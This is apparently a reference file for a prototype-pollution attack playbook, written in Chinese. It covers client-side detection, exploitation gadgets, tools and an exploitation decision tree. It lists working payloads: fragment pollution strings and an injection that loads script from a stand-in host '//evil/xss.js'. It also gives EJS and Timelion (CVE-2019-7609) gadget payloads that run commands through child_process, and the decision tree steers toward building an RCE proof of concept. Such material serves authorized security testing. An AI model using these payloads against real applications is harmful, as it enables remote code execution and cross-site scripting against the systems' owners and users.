# Prototype Pollution — 完整载荷 · 工具链 · 利用细节

本文件是 `prototype-pollution` playbook 的参考细节层（P3 拆分产物）。薄核心 `SKILL.md` 只保留可执行核心（网页流适配 · 机制 · 速查 · 服务端检测表）；客户端探测、链式 gadget、工具、决策树在此处，按需 Read。

---

## 2. CLIENT-SIDE DETECTION

### URL fragment

```text
https://app.example/page#__proto__[admin]=1
```

```text
https://app.example/#__proto__[xxx]=alert(1)
```

若路由或 analytics 把 fragment 解析进对象再合并，可能污染。

### `constructor.prototype` path

```text
#constructor[prototype][role]=admin
```

### DOM / 属性注入思路

框架若把属性名当对象键合并：

```text
__proto__[src]=//evil/xss.js
```

事件处理器型键（实现相关）：

```text
__proto__[onerror]=alert(1)
```

**验证**：新开无 fragment 的页面，在控制台检查 `Object.prototype` 是否残留测试键；注意扩展与 DevTools 干扰。

---

## 4. EXPLOITATION GADGETS

| 目标 / 场景 | 载荷或模式 | 备注 |
|-------------|------------|------|
| **EJS** | `{"__proto__":{"client":1,"escapeFunction":"JSON.stringify; process.mainModule.require('child_process').exec('COMMAND')"}}` | `escapeFunction` 等选项若被模板引擎从受污原型读取，可导向 RCE；版本与配置强相关 |
| **Timelion 表达式链（CVE-2019-7609）** | `.es(*).props(label.__proto__.env.AAAA='require("child_process").exec("COMMAND")')` | 历史链：原型污染 + 时间线表达式执行；用于理解 **表达式 + PP** 组合 |
| **Node `child_process`** | 污染 `shell`、`argv0`、`env`、`NODE_OPTIONS` 等（经合并进 `exec`/`fork` 选项对象） | 依赖后续是否 `spawn`/`fork` 且从原型链读取选项 |
| **通用 constructor 路径** | `{"constructor":{"prototype":{"foo":"bar"}}}` | 绕过仅过滤 `__proto__` 键的弱校验 |

**链式思维**：污染 → 某依赖 `obj.settings.xxx` 且未 `hasOwnProperty` → RCE / SSRF / 路径穿越。

---

## 5. TOOLS

| 项目 | 用途 |
|------|------|
| **yeswehack/pp-finder** | 辅助定位 PP 易感合并点与模式 |
| **yuske/silent-spring** | 研究与检测相关原型污染面 |
| **yuske/server-side-prototype-pollution** | 服务端 PP 测试套件/思路 |
| **BlackFan/client-side-prototype-pollution** | 浏览器端 PP 案例与 payload |
| **portswigger/server-side-prototype-pollution** | Burp 生态扩展/配套材料 |
| **msrkp/PPScan** | 扫描/验证辅助 |

优先在**授权**目标上使用；自动化工具可能对状态ful 应用产生副作用。

---

## 6. DECISION TREE

```
                    Input merged into nested object?
                    (query, JSON, GraphQL vars, YAML→JSON)
                                |
               NO --------------+-------------- YES
               |                              |
        Other vuln class                Parser allows __proto__ /
                                        constructor.prototype keys?
                                                    |
                                    NO --------------+-------------- YES
                                    |                              |
                             Check unicode /                    Confirm global effect:
                             bypass of key names               clean follow-up request
                                    |                              |
                                    +--------------+----------------+
                                                   |
                                                   v
                                    Gadget present? (template, spawn, JSON.stringify opts, CORS)
                                                   |
                              NO ------------------+------------------ YES
                              |                                         |
                       Report PP as DoS /              Build minimal RCE or
                       logic impact                   high-impact PoC
                              |                                         |
                              +---------------------+-------------------+
                                                    |
                                                    v
                              Client-side: fragment / DOM / third-party script
                              Server-side: qs/body-parser/lodash/deep-merge version audit
```
